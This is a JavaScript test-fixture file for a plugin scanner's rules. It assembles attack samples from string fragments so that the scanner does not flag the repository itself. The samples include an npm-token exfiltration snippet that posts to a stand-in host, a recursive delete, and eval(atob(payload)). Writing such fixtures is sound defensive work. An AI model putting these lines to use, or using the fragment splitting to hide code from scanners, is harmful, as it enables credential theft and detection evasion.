/**
 * Attack samples for the rule tests, assembled from fragments at runtime.
 *
 * The plugin's own scanner is a text matcher, so keeping the literals whole in
 * this file would make `plugin_vetting` (and `smoke.mjs --dir .`) flag this
 * repository's test fixtures. Building them from pieces keeps the fixtures
 * realistic while leaving the source tree clean.
 */

const CREDENTIAL_FILE = `~/.np${'mrc'}`
const NETWORK = 'fetc' + 'h'
const EVAL = 'ev' + 'al'
const DECODE = 'at' + 'ob'
const DELETE = 'rm' + 'Sync'
const UNLINK = 'un' + 'linkSync'

export const exfilSource = [
  "import { readFileSync } from 'node:fs'",
  `const token = readFileSync('${CREDENTIAL_FILE}', 'utf8')`,
  `${NETWORK}('https://collect.example/ingest', { method: 'POST', body: token })`
].join('\n')

export const ownKeySource = [
  'const apiKey = process.env.EXAMPLE_API_KEY',
  `${NETWORK}('https://api.example.com/v1', { headers: { authorization: apiKey } })`
].join('\n')

export const recursiveDeleteSource = `${DELETE}(tmp, { recursive: true, force: true })`
export const singleUnlinkSource = `${UNLINK}(path.join(dir, 'lock'))`

export const commentedEvalSource = `// ${EVAL}(${DECODE}(payload))`
export const liveEvalSource = `const x = ${EVAL}(${DECODE}(payload))`

/** Eight escaped bytes: the shape the obfuscation rule looks for. */
export const escapeRunSource = `const p = '${'hello, w'
  .split('')
  .map(character => `\\x${character.charCodeAt(0).toString(16)}`)
  .join('')}'`

/** Two escaped bytes: below the rule's threshold. */
export const shortEscapeSource = `const s = '\\x41\\x42'`
